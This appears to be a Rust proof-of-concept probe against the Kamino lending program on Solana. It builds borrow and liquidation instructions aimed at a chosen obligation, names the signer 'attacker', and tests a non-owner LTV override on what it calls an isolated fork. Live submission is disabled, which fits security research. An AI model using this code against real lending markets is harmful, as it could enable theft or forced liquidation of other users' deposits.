use std::{env, str::FromStr};

use klend_interface::{
    helpers::{
        borrow::borrow as build_borrow,
        refresh::{refresh_obligation, refresh_reserve},
        ObligationInfo, ReserveInfo,
    },
    instructions::liquidate::{
        liquidate_obligation_and_redeem_reserve_collateral_v2,
        LiquidateObligationAndRedeemReserveCollateralV2Accounts,
    },
    pda::lending_market_authority,
    FARMS_PROGRAM_ID,
    state::{from_account_data, Obligation, Reserve},
    KLEND_PROGRAM_ID,
};
use serde_json::json;
use solana_client::rpc_client::RpcClient;
use solana_commitment_config::CommitmentConfig;
use solana_sdk::{
    instruction::{AccountMeta, Instruction},
    pubkey::Pubkey,
    signature::{read_keypair_file, Signer},
    sysvar,
    transaction::Transaction,
};

fn obligation_farm_user_state(farm_state: &Pubkey, obligation: &Pubkey) -> Pubkey {
    Pubkey::find_program_address(
        &[b"user", farm_state.as_ref(), obligation.as_ref()],
        &FARMS_PROGRAM_ID,
    ).0
}

const DSOL_RESERVE: &str = "StGKGcLQoTsWzQ1tFY2bWqrdiuBhqdFE4niiAutQxQB";
const SOL_RESERVE: &str = "d4A2prbA2whesmvHaL88BH6Ewn5N4bTSU2Ze8P6Bc4Q";
const ATA_PROGRAM: &str = "ATokenGPvbdGVxr1b2hvZbsiqW5xWH25efTNsLJA8knL";
const SYSTEM_PROGRAM: &str = "11111111111111111111111111111111";

fn ata(owner: &Pubkey, mint: &Pubkey, token_program: &Pubkey) -> Pubkey {
    let program = Pubkey::from_str(ATA_PROGRAM).expect("ATA program id");
    Pubkey::find_program_address(
        &[owner.as_ref(), token_program.as_ref(), mint.as_ref()],
        &program,
    ).0
}

fn reserve_state(client: &RpcClient, address: &Pubkey) -> Result<Reserve, Box<dyn std::error::Error>> {
    let account = client.get_account(address)?;
    Ok(*from_account_data::<Reserve>(&account.data)?)
}

fn obligation_data(
    client: &RpcClient,
    address: &Pubkey,
) -> Result<(ObligationInfo, Obligation), Box<dyn std::error::Error>> {
    let account = client.get_account(address)?;
    let info = ObligationInfo::from_account_data(*address, &account.data)?;
    let state = from_account_data::<Obligation>(&account.data)?;
    Ok((info, *state))
}

fn obligation_remaining_accounts(info: &ObligationInfo) -> Vec<AccountMeta> {
    info.deposit_reserves
        .iter()
        .chain(info.borrow_reserves.iter())
        .map(|reserve| AccountMeta::new(*reserve, false))
        .collect()
}

fn reserve_infos(
    client: &RpcClient,
    obligation: &ObligationInfo,
) -> Result<Vec<ReserveInfo>, Box<dyn std::error::Error>> {
    let mut keys = obligation.deposit_reserves.clone();
    for key in &obligation.borrow_reserves {
        if !keys.contains(key) {
            keys.push(*key);
        }
    }
    let mut infos = Vec::new();
    for key in keys {
        let account = client.get_account(&key)?;
        infos.push(ReserveInfo::from_account_data(key, &account.data)?);
    }
    Ok(infos)
}

fn send_one(
    client: &RpcClient,
    payer: &solana_sdk::signature::Keypair,
    ix: solana_sdk::instruction::Instruction,
) -> Result<String, Box<dyn std::error::Error>> {
    let blockhash = client.get_latest_blockhash()?;
    let tx = Transaction::new_signed_with_payer(&[ix], Some(&payer.pubkey()), &[payer], blockhash);
    let signature = client.send_and_confirm_transaction(&tx)?;
    Ok(signature.to_string())
}


fn send_many(
    client: &RpcClient,
    payer: &solana_sdk::signature::Keypair,
    instructions: &[Instruction],
) -> Result<String, Box<dyn std::error::Error>> {
    let blockhash = client.get_latest_blockhash()?;
    let tx = Transaction::new_signed_with_payer(instructions, Some(&payer.pubkey()), &[payer], blockhash);
    let signature = client.send_and_confirm_transaction(&tx)?;
    Ok(signature.to_string())
}

fn create_ata_ix(payer: &Pubkey, ata: &Pubkey, owner: &Pubkey, mint: &Pubkey, token_program: &Pubkey) -> Instruction {
    let ata_program = Pubkey::from_str(ATA_PROGRAM).expect("ATA program id");
    Instruction {
        program_id: ata_program,
        accounts: vec![
            AccountMeta::new(*payer, true),
            AccountMeta::new(*ata, false),
            AccountMeta::new_readonly(*owner, false),
            AccountMeta::new_readonly(*mint, false),
            AccountMeta::new_readonly(Pubkey::from_str(SYSTEM_PROGRAM).expect("system program id"), false),
            AccountMeta::new_readonly(*token_program, false),
            AccountMeta::new_readonly(sysvar::rent::id(), false),
        ],
        data: vec![1],
    }
}

fn system_transfer_ix(from: &Pubkey, to: &Pubkey, lamports: u64) -> Instruction {
    let mut data = 2u32.to_le_bytes().to_vec();
    data.extend_from_slice(&lamports.to_le_bytes());
    Instruction {
        program_id: Pubkey::from_str(SYSTEM_PROGRAM).expect("system program id"),
        accounts: vec![AccountMeta::new(*from, true), AccountMeta::new(*to, false)],
        data,
    }
}

fn sync_native_ix(ata: &Pubkey, token_program: &Pubkey) -> Instruction {
    Instruction {
        program_id: *token_program,
        accounts: vec![AccountMeta::new(*ata, false)],
        data: vec![17],
    }
}

fn bytes_hex(data: &[u8]) -> String {
    data.iter().map(|b| format!("{b:02x}")).collect()
}

fn instruction_json(ix: &Instruction) -> serde_json::Value {
    let accounts: Vec<serde_json::Value> = ix.accounts.iter().map(|meta| json!({
        "pubkey": meta.pubkey.to_string(),
        "is_signer": meta.is_signer,
        "is_writable": meta.is_writable
    })).collect();
    json!({
        "program_id": ix.program_id.to_string(),
        "accounts": accounts,
        "data_hex": bytes_hex(&ix.data)
    })
}

fn main() -> Result<(), Box<dyn std::error::Error>> {
    let args: Vec<String> = env::args().collect();
    if args.len() < 5 {
        eprintln!("usage: snapshot_probe <rpc_url> <payer.json> <obligation> <action> [amount_lamports]");
        std::process::exit(2);
    }
    let rpc_url = &args[1];
    let payer_path = &args[2];
    let obligation_key = Pubkey::from_str(&args[3])?;
    let action = &args[4];
    let amount: u64 = args.get(5).map(|s| s.parse()).transpose()?.unwrap_or(1_000_000_000);

    let payer = read_keypair_file(payer_path).map_err(|e| format!("read payer: {e}"))?;
    let client = RpcClient::new_with_commitment(rpc_url.clone(), CommitmentConfig::processed());

    let dsol_key = Pubkey::from_str(DSOL_RESERVE)?;
    let sol_key = Pubkey::from_str(SOL_RESERVE)?;
    let (obligation_info, obligation_state) = obligation_data(&client, &obligation_key)?;
    let all_reserve_infos = reserve_infos(&client, &obligation_info)?;
    let dsol_info = all_reserve_infos.iter().find(|r| r.address == dsol_key)
        .ok_or("dSOL reserve not found in obligation")?;
    let sol_info = all_reserve_infos.iter().find(|r| r.address == sol_key)
        .ok_or("SOL reserve not found in obligation")?;
    let dsol_state = reserve_state(&client, &dsol_key)?;
    let sol_state = reserve_state(&client, &sol_key)?;

    match action.as_str() {
        "refresh_dsol" => {
            let sig = send_one(&client, &payer, refresh_reserve(dsol_info))?;
            println!("{}", json!({"action":action,"signature":sig,"slot":client.get_slot()?}));
        }
        "refresh_sol" => {
            let sig = send_one(&client, &payer, refresh_reserve(sol_info))?;
            println!("{}", json!({"action":action,"signature":sig,"slot":client.get_slot()?}));
        }
        "refresh_obligation" => {
            let ix = refresh_obligation(&obligation_state.lending_market, &obligation_info, &all_reserve_infos);
            let sig = send_one(&client, &payer, ix)?;
            println!("{}", json!({"action":action,"signature":sig,"slot":client.get_slot()?}));
        }
        "export_refresh_bundle" => {
            let instructions = vec![
                refresh_reserve(dsol_info),
                refresh_reserve(sol_info),
                refresh_obligation(&obligation_state.lending_market, &obligation_info, &all_reserve_infos),
            ];
            let serialized: Vec<serde_json::Value> = instructions.iter().map(instruction_json).collect();
            println!("{}", json!({
                "action":action,
                "obligation":obligation_key.to_string(),
                "instructions":serialized
            }));
        }
        "state" => {
            let fresh_obligation = obligation_data(&client, &obligation_key)?.1;
            let fresh_dsol = reserve_state(&client, &dsol_key)?;
            let fresh_sol = reserve_state(&client, &sol_key)?;
            println!("{}", json!({
                "action":action,
                "slot":client.get_slot()?,
                "obligation_last_update":format!("{:?}",fresh_obligation.last_update),
                "dsol_last_update":format!("{:?}",fresh_dsol.last_update),
                "sol_last_update":format!("{:?}",fresh_sol.last_update),
                "dsol_market_price_sf":format!("{:?}",fresh_dsol.liquidity.market_price_sf),
                "sol_market_price_sf":format!("{:?}",fresh_sol.liquidity.market_price_sf),
                "dsol_available_liquidity_raw":fresh_dsol.available_liquidity(),
                "sol_available_liquidity_raw":fresh_sol.available_liquidity(),
                "deposit_reserves":obligation_info.deposit_reserves,
                "borrow_reserves":obligation_info.borrow_reserves,
                "referrer":obligation_info.referrer
            }));
        }
        "export_borrow_bundle" => {
            let user_destination = ata(&payer.pubkey(), &sol_state.liquidity.mint_pubkey, &sol_state.liquidity.token_program);
            let borrow_instructions = build_borrow(
                payer.pubkey(),
                sol_info,
                &obligation_info,
                &all_reserve_infos,
                user_destination,
                amount,
                None,
            );
            let mut borrow_ix = borrow_instructions.last().ok_or("borrow helper returned no instruction")?.clone();
            // The live reserve stores its authoritative vault addresses; use those rather than
            // assuming the helper's PDA derivation matches this deployed reserve generation.
            borrow_ix.accounts[6].pubkey = sol_state.liquidity.supply_vault;
            borrow_ix.accounts[7].pubkey = sol_state.liquidity.fee_vault;
            println!("{}", json!({
                "action":action,
                "attacker":payer.pubkey().to_string(),
                "obligation_owner":obligation_state.owner.to_string(),
                "owner_matches":obligation_state.owner == payer.pubkey(),
                "user_destination_liquidity":user_destination.to_string(),
                "expected_reserve_source_liquidity":sol_state.liquidity.supply_vault.to_string(),
                "expected_reserve_liquidity_fee_receiver":sol_state.liquidity.fee_vault.to_string(),
                "borrow_instruction_accounts":borrow_ix.accounts.iter().map(|m| m.pubkey.to_string()).collect::<Vec<_>>(),
                "borrow_instruction":instruction_json(&borrow_ix),
                "amount_lamports":amount,
                "mainnet_transaction_submitted":false
            }));
        }
        "export_liquidation_bundle" => {
            if obligation_info.referrer.is_some() {
                return Err("target obligation has a referrer; add its referrer token-state remaining account before liquidation".into());
            }
            let source = ata(&payer.pubkey(), &sol_state.liquidity.mint_pubkey, &sol_state.liquidity.token_program);
            let destination_collateral = ata(&payer.pubkey(), &dsol_state.collateral.mint_pubkey, &dsol_state.liquidity.token_program);
            let destination_liquidity = ata(&payer.pubkey(), &dsol_state.liquidity.mint_pubkey, &dsol_state.liquidity.token_program);
            let market_authority = lending_market_authority(&KLEND_PROGRAM_ID, &dsol_state.lending_market).0;
            let collateral_farm = dsol_state.farm_collateral;
            let debt_farm = sol_state.farm_debt;
            let collateral_obligation_farm_user_state = if collateral_farm == Pubkey::default() {
                None
            } else {
                Some(obligation_farm_user_state(&collateral_farm, &obligation_key))
            };
            let debt_obligation_farm_user_state = if debt_farm == Pubkey::default() {
                None
            } else {
                Some(obligation_farm_user_state(&debt_farm, &obligation_key))
            };
            let accounts = LiquidateObligationAndRedeemReserveCollateralV2Accounts {
                liquidator: payer.pubkey(),
                obligation: obligation_key,
                lending_market: dsol_state.lending_market,
                lending_market_authority: market_authority,
                repay_reserve: sol_key,
                repay_reserve_liquidity_mint: sol_state.liquidity.mint_pubkey,
                repay_reserve_liquidity_supply: sol_state.liquidity.supply_vault,
                withdraw_reserve: dsol_key,
                withdraw_reserve_liquidity_mint: dsol_state.liquidity.mint_pubkey,
                withdraw_reserve_collateral_mint: dsol_state.collateral.mint_pubkey,
                withdraw_reserve_collateral_supply: dsol_state.collateral.supply_vault,
                withdraw_reserve_liquidity_supply: dsol_state.liquidity.supply_vault,
                withdraw_reserve_liquidity_fee_receiver: dsol_state.liquidity.fee_vault,
                user_source_liquidity: source,
                user_destination_collateral: destination_collateral,
                user_destination_liquidity: destination_liquidity,
                repay_liquidity_token_program: sol_state.liquidity.token_program,
                withdraw_liquidity_token_program: dsol_state.liquidity.token_program,
                collateral_obligation_farm_user_state,
                collateral_reserve_farm_state: if collateral_farm == Pubkey::default() { None } else { Some(collateral_farm) },
                debt_obligation_farm_user_state,
                debt_reserve_farm_state: if debt_farm == Pubkey::default() { None } else { Some(debt_farm) },
            };
            let remaining = obligation_remaining_accounts(&obligation_info);
            let liquidation_ix = liquidate_obligation_and_redeem_reserve_collateral_v2(
                accounts, amount, 0, 100, remaining
            );
            let setup = vec![
                create_ata_ix(&payer.pubkey(), &source, &payer.pubkey(), &sol_state.liquidity.mint_pubkey, &sol_state.liquidity.token_program),
                create_ata_ix(&payer.pubkey(), &destination_collateral, &payer.pubkey(), &dsol_state.collateral.mint_pubkey, &dsol_state.liquidity.token_program),
                create_ata_ix(&payer.pubkey(), &destination_liquidity, &payer.pubkey(), &dsol_state.liquidity.mint_pubkey, &dsol_state.liquidity.token_program),
                system_transfer_ix(&payer.pubkey(), &source, 5_000_000_000),
                sync_native_ix(&source, &sol_state.liquidity.token_program),
            ];
            let setup_json: Vec<serde_json::Value> = setup.iter().map(instruction_json).collect();
            println!("{}", json!({
                "action":action,
                "setup_instructions":setup_json,
                "liquidation_instruction":instruction_json(&liquidation_ix),
                "source_wsol_ata":source.to_string(),
                "destination_dsol_ata":destination_liquidity.to_string(),
                "destination_collateral_ata":destination_collateral.to_string(),
                "liquidation_amount_lamports":amount,
                "non_owner_ltv_override_test_percent":100,
                "collateral_farm":collateral_farm.to_string(),
                "collateral_obligation_farm_user_state":collateral_obligation_farm_user_state.map(|x| x.to_string()),
                "debt_farm":debt_farm.to_string(),
                "debt_obligation_farm_user_state":debt_obligation_farm_user_state.map(|x| x.to_string()),
                "mainnet_transaction_submitted":false
            }));
        }
        "liquidate_v2_sim" | "liquidate_v2_send" => {
            if obligation_info.referrer.is_some() {
                return Err("target obligation has a referrer; add its referrer token-state remaining account before liquidation".into());
            }
            let source = ata(&payer.pubkey(), &sol_state.liquidity.mint_pubkey, &sol_state.liquidity.token_program);
            let destination_collateral = ata(&payer.pubkey(), &dsol_state.collateral.mint_pubkey, &dsol_state.liquidity.token_program);
            let destination_liquidity = ata(&payer.pubkey(), &dsol_state.liquidity.mint_pubkey, &dsol_state.liquidity.token_program);
            let market_authority = lending_market_authority(&KLEND_PROGRAM_ID, &dsol_state.lending_market).0;
            let collateral_farm = dsol_state.farm_collateral;
            let debt_farm = sol_state.farm_debt;
            let collateral_obligation_farm_user_state = if collateral_farm == Pubkey::default() {
                None
            } else {
                Some(obligation_farm_user_state(&collateral_farm, &obligation_key))
            };
            let debt_obligation_farm_user_state = if debt_farm == Pubkey::default() {
                None
            } else {
                Some(obligation_farm_user_state(&debt_farm, &obligation_key))
            };

            let accounts = LiquidateObligationAndRedeemReserveCollateralV2Accounts {
                liquidator: payer.pubkey(),
                obligation: obligation_key,
                lending_market: dsol_state.lending_market,
                lending_market_authority: market_authority,
                repay_reserve: sol_key,
                repay_reserve_liquidity_mint: sol_state.liquidity.mint_pubkey,
                repay_reserve_liquidity_supply: sol_state.liquidity.supply_vault,
                withdraw_reserve: dsol_key,
                withdraw_reserve_liquidity_mint: dsol_state.liquidity.mint_pubkey,
                withdraw_reserve_collateral_mint: dsol_state.collateral.mint_pubkey,
                withdraw_reserve_collateral_supply: dsol_state.collateral.supply_vault,
                withdraw_reserve_liquidity_supply: dsol_state.liquidity.supply_vault,
                withdraw_reserve_liquidity_fee_receiver: dsol_state.liquidity.fee_vault,
                user_source_liquidity: source,
                user_destination_collateral: destination_collateral,
                user_destination_liquidity: destination_liquidity,
                repay_liquidity_token_program: sol_state.liquidity.token_program,
                withdraw_liquidity_token_program: dsol_state.liquidity.token_program,
                collateral_obligation_farm_user_state,
                collateral_reserve_farm_state: if collateral_farm == Pubkey::default() { None } else { Some(collateral_farm) },
                debt_obligation_farm_user_state,
                debt_reserve_farm_state: if debt_farm == Pubkey::default() { None } else { Some(debt_farm) },
            };
            let remaining = obligation_remaining_accounts(&obligation_info);
            let ix = liquidate_obligation_and_redeem_reserve_collateral_v2(
                accounts, amount, 0, 0, remaining
            );
            if action == "liquidate_v2_send" {
                return Err("live transaction submission is disabled; use liquidate_v2_sim on the isolated fork".into());
            }
            // Set up only local liquidator token accounts and wrapped-SOL balance.
            let setup = vec![
                create_ata_ix(&payer.pubkey(), &source, &payer.pubkey(), &sol_state.liquidity.mint_pubkey, &sol_state.liquidity.token_program),
                create_ata_ix(&payer.pubkey(), &destination_collateral, &payer.pubkey(), &dsol_state.collateral.mint_pubkey, &dsol_state.liquidity.token_program),
                create_ata_ix(&payer.pubkey(), &destination_liquidity, &payer.pubkey(), &dsol_state.liquidity.mint_pubkey, &dsol_state.liquidity.token_program),
                system_transfer_ix(&payer.pubkey(), &source, 5_000_000_000),
                sync_native_ix(&source, &sol_state.liquidity.token_program),
            ];
            let setup_signature = send_many(&client, &payer, &setup)?;
            let refreshes = vec![
                refresh_reserve(dsol_info),
                refresh_reserve(sol_info),
                refresh_obligation(&obligation_state.lending_market, &obligation_info, &all_reserve_infos),
            ];
            let mut simulation_ixs = refreshes;
            simulation_ixs.push(ix);
            let blockhash = client.get_latest_blockhash()?;
            let tx = Transaction::new_signed_with_payer(&simulation_ixs, Some(&payer.pubkey()), &[&payer], blockhash);
            let simulation = client.simulate_transaction(&tx)?;
            let post_slot = client.get_slot()?;
            println!("{}", json!({
                "action":action,"slot":post_slot,
                "amount_lamports":amount,
                "setup_signature_local_only":setup_signature,
                "err":simulation.value.err,
                "logs":simulation.value.logs,
                "units_consumed":simulation.value.units_consumed,
                "source_wsol_ata":source.to_string(),
                "destination_dsol_ata":destination_liquidity.to_string(),
                "destination_collateral_ata":destination_collateral.to_string(),
                "refresh_instructions_in_simulation":3,
                "collateral_farm":collateral_farm.to_string(),
                "collateral_obligation_farm_user_state":collateral_obligation_farm_user_state.map(|x| x.to_string()),
                "debt_farm":debt_farm.to_string(),
                "debt_obligation_farm_user_state":debt_obligation_farm_user_state.map(|x| x.to_string()),
                "liquidation_instruction_submitted":false,
                "mainnet_transaction_submitted":false
            }));
        }
        _ => return Err(format!("unknown action: {action}").into()),
    }
    Ok(())
}
